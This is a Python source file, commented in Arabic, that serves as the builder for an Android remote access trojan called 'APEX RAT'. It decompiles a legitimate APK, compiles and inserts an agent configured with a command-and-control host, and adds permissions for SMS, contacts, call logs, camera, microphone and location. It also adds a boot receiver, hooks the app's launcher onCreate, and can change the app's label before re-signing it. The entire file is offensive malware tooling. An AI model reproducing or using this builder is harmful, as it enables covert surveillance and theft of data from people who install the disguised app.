#!/usr/bin/env python3
"""APEX RAT builder — يحقن الوكيل داخل APK شرعي ويوقّعه.

    python build.py --apk original.apk --host http://1.2.3.4:8000 --out bound.apk
"""
import argparse
import glob
import os
import re
import shutil
import subprocess
import sys
import tempfile
from pathlib import Path

ROOT = Path(__file__).resolve().parent
AGENT = ROOT.parent / "agent" / "java"
PKG = "apx.apex"
SMALI = "apx/apex"

PERMS = [
    "android.permission.INTERNET",
    "android.permission.ACCESS_NETWORK_STATE",
    "android.permission.READ_SMS",
    "android.permission.READ_CONTACTS",
    "android.permission.READ_CALL_LOG",
    "android.permission.READ_PHONE_STATE",
    "android.permission.CAMERA",
    "android.permission.RECORD_AUDIO",
    "android.permission.ACCESS_FINE_LOCATION",
    "android.permission.ACCESS_COARSE_LOCATION",
    "android.permission.READ_EXTERNAL_STORAGE",
    "android.permission.WRITE_EXTERNAL_STORAGE",
    "android.permission.RECEIVE_BOOT_COMPLETED",
    "android.permission.WAKE_LOCK",
    "android.permission.FOREGROUND_SERVICE",
    "android.permission.POST_NOTIFICATIONS",
    "android.permission.VIBRATE",
]

def sh(cmd, **kw):
    print("  $", " ".join(str(c) for c in cmd))
    subprocess.run([str(c) for c in cmd], check=True, **kw)

def sdk_root() -> Path:
    for key in ("ANDROID_HOME", "ANDROID_SDK_ROOT"):
        if os.environ.get(key):
            return Path(os.environ[key])
    for guess in (Path.home() / "Android/Sdk", Path("/opt/android-sdk"), Path("/usr/lib/android-sdk")):
        if guess.exists():
            return guess
    sys.exit("[-] لم أجد Android SDK — صدّر ANDROID_HOME")

def tool(name: str) -> str:
    hits = sorted(glob.glob(str(sdk_root() / "build-tools" / "*" / name)), reverse=True)
    if hits:
        return hits[0]
    found = shutil.which(name)
    if found:
        return found
    sys.exit(f"[-] الأداة مفقودة: {name}")

def android_jar() -> str:
    hits = sorted(glob.glob(str(sdk_root() / "platforms" / "android-*" / "android.jar")), reverse=True)
    if not hits:
        sys.exit("[-] android.jar مفقود — ثبّت platform-tools + platform")
    return hits[0]

def build_dex(work: Path, host: str, poll: int) -> Path:
    src = work / "src" / SMALI
    src.mkdir(parents=True)
    for f in AGENT.glob("*.java"):
        shutil.copy(f, src / f.name)
    (src / "Config.java").write_text(
        f"package {PKG};\n\npublic final class Config {{\n"
        f'    public static final String HOST = "{host}";\n'
        f"    public static final int POLL = {poll};\n}}\n", encoding="utf-8")

    classes = work / "classes"
    classes.mkdir()
    sh(["javac", "-nowarn", "-source", "8", "-target", "8",
        "-bootclasspath", android_jar(), "-d", classes] + [str(p) for p in src.glob("*.java")])

    dex = work / "dex"
    dex.mkdir()
    sh([tool("d8"), "--lib", android_jar(), "--min-api", "21", "--output", dex]
       + [str(p) for p in classes.rglob("*.class")])
    return dex / "classes.dex"

def patch_manifest(path: Path) -> None:
    xml = path.read_text(encoding="utf-8")
    perms = "".join(f'    <uses-permission android:name="{p}"/>\n' for p in PERMS
                    if p not in xml)
    xml = xml.replace("<application", perms + "    <application", 1)

    inject = (
        f'        <service android:name="{PKG}.ApexService" android:exported="false"/>\n'
        f'        <receiver android:name="{PKG}.BootReceiver" android:exported="true">\n'
        f'            <intent-filter>\n'
        f'                <action android:name="android.intent.action.BOOT_COMPLETED"/>\n'
        f'            </intent-filter>\n'
        f'        </receiver>\n'
        f'        <activity android:name="{PKG}.MainActivity" android:exported="true"/>\n'
    )
    xml = xml.replace("</application>", inject + "    </application>", 1)
    path.write_text(xml, encoding="utf-8")

def launcher_activity(xml: str):
    for block in re.findall(r"<activity[^>]*>.*?</activity>", xml, re.S):
        if "android.intent.action.MAIN" in block and "LAUNCHER" in block:
            m = re.search(r'android:name="([^"]+)"', block)
            if m:
                return m.group(1)
    return None

def inject_boot(work: Path, activity: str) -> bool:
    rel = activity.replace(".", "/") + ".smali"
    for base in ("smali", "smali_classes2", "smali_classes3"):
        target = work / base / rel
        if not target.exists():
            continue
        txt = target.read_text(encoding="utf-8", errors="ignore")
        m = re.search(r"\.method[^\n]*onCreate\(Landroid/os/Bundle;\)V\n", txt)
        if not m:
            continue
        loc = re.compile(r"^[ \t]*\.locals[ \t]+\d+[ \t]*$", re.M).search(txt, m.end())
        if not loc:
            continue
        hook = "\n    invoke-static {p0}, Lapx/apex/Agent;->boot(Landroid/content/Context;)V\n"
        target.write_text(txt[:loc.end()] + hook + txt[loc.end():], encoding="utf-8")
        print(f"  [+] تم حقن الإقلاع في {activity}")
        return True
    return False

def keystore(path: Path) -> None:
    if path.exists():
        return
    sh(["keytool", "-genkeypair", "-keystore", path, "-alias", "apex",
        "-keyalg", "RSA", "-keysize", "2048", "-validity", "10000",
        "-storepass", "apex123", "-keypass", "apex123", "-dname", "CN=APEX"])

def main() -> None:
    ap = argparse.ArgumentParser()
    ap.add_argument("--apk", required=True, help="APK شرعي أصلي")
    ap.add_argument("--host", required=True, help="http://IP:PORT")
    ap.add_argument("--out", default="bound.apk")
    ap.add_argument("--poll", type=int, default=5)
    ap.add_argument("--name", default="", help="اسم التطبيق الظاهر")
    args = ap.parse_args()

    target = Path(args.apk).resolve()
    if not target.exists():
        sys.exit("[-] APK غير موجود")

    work = Path(tempfile.mkdtemp(prefix="apex_"))
    print("[1/6] فك الحزمة")
    sh([tool("apktool"), "d", "-f", "-q", target, "-o", work / "app"])

    print("[2/6] بناء الوكيل")
    dex = build_dex(work, args.host.rstrip("/"), args.poll)

    print("[3/6] حقن dex + المانيفست")
    app = work / "app"
    name = "classes.dex" if not (app / "classes.dex").exists() else "classes2.dex"
    shutil.copy(dex, app / name)
    manifest = app / "AndroidManifest.xml"
    patch_manifest(manifest)

    if args.name:
        xml = manifest.read_text(encoding="utf-8")
        xml = re.sub(r'android:label="[^"]*"', f'android:label="{args.name}"', xml, count=1)
        manifest.write_text(xml, encoding="utf-8")

    act = launcher_activity(manifest.read_text(encoding="utf-8"))
    if not (act and inject_boot(app, act)):
        print("  [!] تعذّر حقن onCreate — سيظهر أيقونة مستقلة، افتحها مرة واحدة")

    print("[4/6] إعادة التغليف")
    unsigned = work / "unsigned.apk"
    sh([tool("apktool"), "b", "-q", app, "-o", unsigned])

    print("[5/6] محاذاة")
    aligned = work / "aligned.apk"
    sh([tool("zipalign"), "-f", "4", unsigned, aligned])

    print("[6/6] توقيع")
    ks = ROOT / "apex.keystore"
    keystore(ks)
    sh([tool("apksigner"), "sign", "--ks", ks, "--ks-pass", "pass:apex123",
        "--key-pass", "pass:apex123", "--out", Path(args.out).resolve(), aligned])

    print(f"\n[✓] جاهز: {Path(args.out).resolve()}")
    print(f"    الحجم: {Path(args.out).stat().st_size // 1024} KB")

if __name__ == "__main__":
    main()